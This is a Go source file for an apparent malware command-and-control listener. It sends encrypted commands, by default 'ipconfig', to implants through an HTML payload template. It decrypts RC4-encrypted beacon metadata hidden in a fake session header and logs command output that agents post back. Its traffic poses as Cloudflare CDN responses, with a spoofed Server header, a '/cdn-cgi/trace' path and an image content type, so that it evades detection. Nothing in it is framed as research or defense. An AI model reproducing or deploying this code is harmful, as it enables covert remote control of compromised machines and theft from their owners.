package main

import (
	"context"
	"crypto/rand"
	"crypto/rc4"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"github.com/gin-gonic/gin"
	"os/signal"
	"syscall"
	"time"

	"io"
	"log"
	"net"
	"net/http"
	"os"
	"strings"
)

var (
	HOST          = "192.168.3.1"
	PORT          = 9090
	URI           = "/cdn-cgi/trace"
	IS_HTTPS      = false
	SSLCertPath   = "static/server.crt"
	SSLKeyPath    = "static/server.key"
	payloadPath   = "static/payload.html"
	pageErrorPath = "static/404.html"
	HBHeader      = "X-Session-Id"
	HBPrefix      = "session="
	EncryptKey    = "01234567890123456789"
	placeholder   = "{{.Cmd}}"
	taskData      = "ipconfig"
)

func main() {
	srv := ListenerStart()

	quit := make(chan os.Signal, 1)
	signal.Notify(quit, os.Interrupt, syscall.SIGTERM)
	<-quit // 阻塞直到 Ctrl-C
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if err := srv.Shutdown(ctx); err != nil {
		fmt.Println("Server forced to shutdown:", err)
	}
	fmt.Println("Server exited")
}

func ListenerStart() *http.Server {

	var err error

	// 设置gin的模式为debug模式并注册路由
	gin.SetMode(gin.DebugMode)
	router := gin.New()
	router.GET(URI, processRequest)
	router.POST(URI, processResponse)

	// 创建http服务对象
	server := &http.Server{
		Addr:    fmt.Sprintf("%s:%d", HOST, PORT),
		Handler: router,
	}

	// 启动https服务或http服务
	if IS_HTTPS {
		go func() {
			err = server.ListenAndServeTLS(SSLCertPath, SSLKeyPath)
			if err != nil && !errors.Is(err, http.ErrServerClosed) {
				fmt.Printf("Error starting HTTPS server: %v\n", err)
				return
			}
		}()

		fmt.Printf("   Started listener: https://%s:%d%s\n", HOST, PORT, URI)

	} else {
		go func() {
			err = server.ListenAndServe()
			if err != nil && !errors.Is(err, http.ErrServerClosed) {
				fmt.Printf("Error starting HTTP server: %v\n", err)
				return
			}
		}()

		fmt.Printf("   Started listener: http://%s:%d%s\n", HOST, PORT, URI)
	}

	return server
}

func parseBeat(ctx *gin.Context) error {

	// 1. 解析 Cookie 里的 SESSIONID
	cookie := ctx.Request.Header.Get(HBHeader)
	if !strings.HasPrefix(cookie, HBPrefix) {
		return errors.New("no SESSIONID in cookie")
	}
	beatB64 := strings.TrimPrefix(cookie, HBPrefix)

	// 2. base64url 解码
	beaconInfoCrypt, err := base64.RawURLEncoding.DecodeString(beatB64)
	if err != nil || len(beaconInfoCrypt) < 8 {
		return errors.New("failed to decode beat")
	}

	// 3. RC4 解密
	rc4crypt, err := rc4.NewCipher([]byte(EncryptKey))
	if err != nil {
		return errors.New("rc4 decrypt error")
	}
	beaconInfo := make([]byte, len(beaconInfoCrypt))
	rc4crypt.XORKeyStream(beaconInfo, beaconInfoCrypt)

	// 4. 输出metaData
	metaData := string(beaconInfo)
	fmt.Printf("   Beat metaData: %s\n", metaData)
	return nil
}

func processRequest(ctx *gin.Context) {

	// 解析心跳包
	parseBeat(ctx)

	// 获取客户端IP
	externalIP := clientIP(ctx.Request)
	fmt.Printf("   Received request from %s\n", externalIP)

	// 将任务数据嵌入到html模板中
	payload, err := os.ReadFile(payloadPath)
	if err != nil {
		pageError(ctx)
		return
	}

	// RC4 加密
	encryptData, err := RC4Crypt([]byte(taskData), []byte(EncryptKey))
	if err != nil {
		pageError(ctx)
		return
	}

	// 嵌入任务数据到html模板中
	html := []byte(strings.ReplaceAll(string(payload), placeholder, string(encryptData)))

	// 设置响应头并返回加密数据
	setHeaders(ctx)
	_, _ = ctx.Writer.Write(html)

}

func processResponse(ctx *gin.Context) {

	// 解析心跳包
	parseBeat(ctx)

	// 获取客户端IP
	externalIP := clientIP(ctx.Request)
	fmt.Printf("   Received request from %s\n", externalIP)

	// 处理 agent 数据
	// 读取原始 body
	bodyBytes, _ := io.ReadAll(ctx.Request.Body)
	defer ctx.Request.Body.Close()

	// 解密 body
	decryptedData, err := RC4Crypt(bodyBytes, []byte(EncryptKey))
	if err != nil {
		pageError(ctx)
		return
	}
	log.Printf("[HTTP] ← String view:\n%s", string(decryptedData))

	// 返回成功响应
	setHeaders(ctx)
	ctx.AbortWithStatus(http.StatusOK)
}

func setHeaders(c *gin.Context) {
	c.Header("Server", "cloudflare")
	c.Header("Cache-Control", "public, max-age=31536000, immutable")
	c.Header("ETag", `"`+randString(10)+`"`) // 每次不同，防重放指纹
	c.Header("Accept-Ranges", "bytes")       // 允许断点续传，CDN 标配
	c.Header("Content-Type", "image/webp")   // 常见二进制类型，不会解析
}

func randString(n int) string {
	b := make([]byte, n/2+1) // hex 长度翻倍
	rand.Read(b)
	return hex.EncodeToString(b)[:n]
}

func pageError(ctx *gin.Context) {
	ctx.Writer.WriteHeader(http.StatusNotFound)
	html, _ := os.ReadFile(pageErrorPath)
	_, _ = ctx.Writer.Write(html)
}

func clientIP(r *http.Request) string {
	// 1. 取出 X-Forwarded-For 最左侧 IP
	xffRaw := r.Header.Get("X-Forwarded-For")
	leftmostIP := strings.TrimSpace(strings.Split(xffRaw, ",")[0])

	// 2. 备用：X-Real-IP
	realIP := strings.TrimSpace(r.Header.Get("X-Real-Ip"))

	// 3. 优先使用 XFF 左侧，空再用 XRI
	candidate := leftmostIP
	if candidate == "" {
		candidate = realIP
	}

	// 4. 校验合法性
	if parsed := net.ParseIP(candidate); parsed != nil {
		return parsed.String()
	}

	// 5. 兜底：TCP 连接地址去端口
	host, _, _ := net.SplitHostPort(r.RemoteAddr)
	return host
}

func RC4Crypt(data []byte, key []byte) ([]byte, error) {
	rc4crypt, encrypt := rc4.NewCipher(key)
	if encrypt != nil {
		return nil, errors.New("rc4 crypt error")
	}
	decryptData := make([]byte, len(data))
	rc4crypt.XORKeyStream(decryptData, data)
	return decryptData, nil
}
